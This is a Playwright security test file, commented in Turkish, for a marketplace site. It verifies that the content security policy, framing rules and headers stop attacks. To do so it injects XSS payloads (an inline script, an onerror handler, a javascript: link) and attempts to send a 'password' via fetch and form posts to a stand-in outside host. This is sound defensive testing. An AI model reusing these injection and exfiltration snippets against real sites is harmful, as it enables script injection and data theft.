import { readFileSync } from 'node:fs'
import { test as plain, type Page } from '@playwright/test'
import { REVIEW_MAX_PHOTOS, SETTING_BOUNDS } from '@sepotto/shared'
import { SITE_HEADERS } from '../security-headers.ts'
import { expect, test } from './support/fixtures.ts'
import { runData, sessionFile } from './support/run-data.ts'

/**
 * Tarayıcı güvenliği (karar #109): sayfaya bir şekilde sokulan betik çalışmaz, dışarıya veri gidemez, site başka sitenin içinde
 * açılamaz. Sitenin kendi özelliklerinin kurala takılmadığını öteki bütün testler denetler (support/fixtures.ts); burada kuralın
 * saldırıyı gerçekten durdurduğu denenir, bu yüzden saldırı testleri ihlal bekçisi olmayan düz `test` ile yazılır.
 */

/** Sayfanın kendi betiği gibi çalıştırır: Playwright'ın `evaluate`'i kurala tabi değildir, eklediği öğe tabidir */
async function inject(page: Page, make: (w: { sizdi?: string[] }) => void) {
  await page.evaluate(make as () => void)
  await page.waitForTimeout(300)
}
const leaked = (page: Page) => page.evaluate(() => (window as { sizdi?: string[] }).sizdi ?? [])

plain.describe('saldırı denemeleri', () => {
  for (const path of ['/', '/giris', '/ilanlar', '/tanitim.html']) {
    plain(`${path}: sokulan satır içi betik, olay betiği ve javascript: bağlantısı çalışmaz`, async ({ page }) => {
      await page.goto(path)
      await page.evaluate(() => {
        const s = document.createElement('script')
        s.textContent = "(window.sizdi ??= []).push('betik')"
        document.body.append(s)
        const box = document.createElement('div')
        box.innerHTML = `<img src="/yok.png" onerror="(window.sizdi ??= []).push('olay')"><a id="js" href="javascript:(window.sizdi ??= []).push('bağlantı')">x</a>`
        document.body.append(box)
        document.getElementById('js')!.click()
      })
      await page.waitForTimeout(400)
      expect(await leaked(page)).toEqual([])
    })
  }

  plain('dış adresten betik, istek, görsel, çerçeve ve form: hiçbiri tarayıcıdan çıkmaz', async ({ page }) => {
    const outside: string[] = []
    await page.context().route(/disarisi\.example/, (route) => {
      outside.push(route.request().url())
      return route.fulfill({ status: 200, body: "(window.sizdi ??= []).push('dış betik')", contentType: 'text/javascript' })
    })
    await page.goto('/giris')
    await inject(page, () => {
      const add = (tag: string, attrs: Record<string, string>) => document.body.append(Object.assign(document.createElement(tag), attrs))
      add('script', { src: 'https://disarisi.example/x.js' })
      add('img', { src: 'https://disarisi.example/x.png' })
      add('iframe', { src: 'https://disarisi.example/x' })
      void fetch('https://disarisi.example/veri', { method: 'POST', mode: 'no-cors', body: 'şifre' }).catch(() => undefined)
      const form = document.createElement('form')
      Object.assign(form, { action: 'https://disarisi.example/form', method: 'post' })
      document.body.append(form)
      form.submit()
    })
    expect(outside).toEqual([])
    expect(await leaked(page)).toEqual([])
    // Engellenen form gönderimi Playwright'a "gezinme sürüyor" gibi görünür: adres sayfanın kendisinden okunur
    expect(await page.evaluate(() => window.location.pathname)).toBe('/giris')
  })

  plain('başka site Sepotto’yu çerçeve içinde açamaz', async ({ page, baseURL }) => {
    await page.route('https://baska-site.example/', (route) =>
      route.fulfill({ contentType: 'text/html', body: `<iframe src="${baseURL}/giris" style="width:900px;height:700px"></iframe>` }),
    )
    await page.goto('https://baska-site.example/')
    await page.waitForTimeout(1_000)
    await expect(page.frameLocator('iframe').getByLabel('E-posta')).toHaveCount(0)
  })
})

test('yayın sunucusunun ayarı aynı başlıkları verir (deploy/Caddyfile)', () => {
  const caddy = readFileSync(new URL('../../../deploy/Caddyfile', import.meta.url), 'utf8')
  for (const [name, value] of Object.entries(SITE_HEADERS)) expect(caddy).toContain(`${name} "${value}"`)
  expect(caddy).toContain('Strict-Transport-Security "max-age=31536000"')
  // Arama metni iki günlüğe de yazılmaz: sunucuya giden `q`, sayfa adresindeki `ara` (karar #120)
  for (const name of ['q', 'ara']) expect(caddy.match(new RegExp(`delete ${name}$`, 'gm'))).toHaveLength(2)
  // Geçerli en büyük istek (üç değerlendirme fotoğrafı) geri çevrilmez
  const limit = Number(/max_size (\d+)MiB/.exec(caddy)?.[1])
  expect(limit).toBeGreaterThan(REVIEW_MAX_PHOTOS * SETTING_BOUNDS.maxPhotoSizeMb.max)
})

test('e-postadaki bağlantının anahtarı tarayıcının deposuna yazılmaz (karar #120)', async ({ page }) => {
  const token = 'uydurma-token-degeri-1234567890abcdefghijklmnop'
  await page.goto(`/yeni-sifre#${token}`)
  await page.goto('/')
  const stored = await page.evaluate(() => JSON.stringify({ ...sessionStorage, ...localStorage }))
  // Kaydırma yerleri gerçekten saklanıyor ki denetim boşa geçmesin
  expect(stored).toContain('/yeni-sifre')
  expect(stored).not.toContain(token)
})

test('sayfaların başlıkları, arama motoru dosyası ve paylaşım kartı', async ({ request }) => {
  const home = await request.get('/')
  expect(home.headers()).toMatchObject({
    'x-content-type-options': 'nosniff',
    'x-frame-options': 'SAMEORIGIN',
    'referrer-policy': 'strict-origin-when-cross-origin',
  })
  expect(home.headers()['content-security-policy']).toContain("frame-ancestors 'self'")
  const html = await home.text()
  // Kural, sayfadaki ilk betikten önce ve tek
  expect(html.match(/http-equiv="Content-Security-Policy"/g)).toHaveLength(1)
  expect(html.indexOf('Content-Security-Policy')).toBeLessThan(html.indexOf('<script'))
  expect(html).not.toMatch(/script-src[^;"]*unsafe/)
  expect(html).toContain('property="og:image"')

  const robots = await (await request.get('/robots.txt')).text()
  expect(robots).toContain('Disallow: /yonetim')
  expect(robots).not.toContain('Disallow: /api')
})

test.describe('sekme başlıkları', () => {
  test.use({ storageState: sessionFile('owner') })

  test('üye sayfaları: sekmede sayfanın adı yazar; bulunamayan sayfa da', async ({ page }) => {
    for (const [path, title] of [
      ['/hesabim', 'Hesabım'],
      ['/hesabim/bilgiler', 'Kişisel bilgiler'],
      ['/siparislerim', 'Siparişlerim'],
      ['/satislarim', 'Satışlarım'],
      ['/ilanlarim', 'İlanlarım'],
      ['/favorilerim', 'Favorilerim'],
      ['/bildirimler', 'Bildirimler'],
      ['/ilan-ver', 'İlan Ver'],
      ['/boyle-bir-sayfa-yok', 'Aradığınız sayfa bulunamadı'],
    ] as const) {
      await page.goto(path)
      await expect(page).toHaveTitle(`${title} · Sepotto`)
    }
    const { category } = runData()
    await page.goto(`/ilanlar?q=${encodeURIComponent(category.children.kitap.name)}`)
    await expect(page).toHaveTitle(`"${category.children.kitap.name}" için sonuçlar · Sepotto`)
  })
})
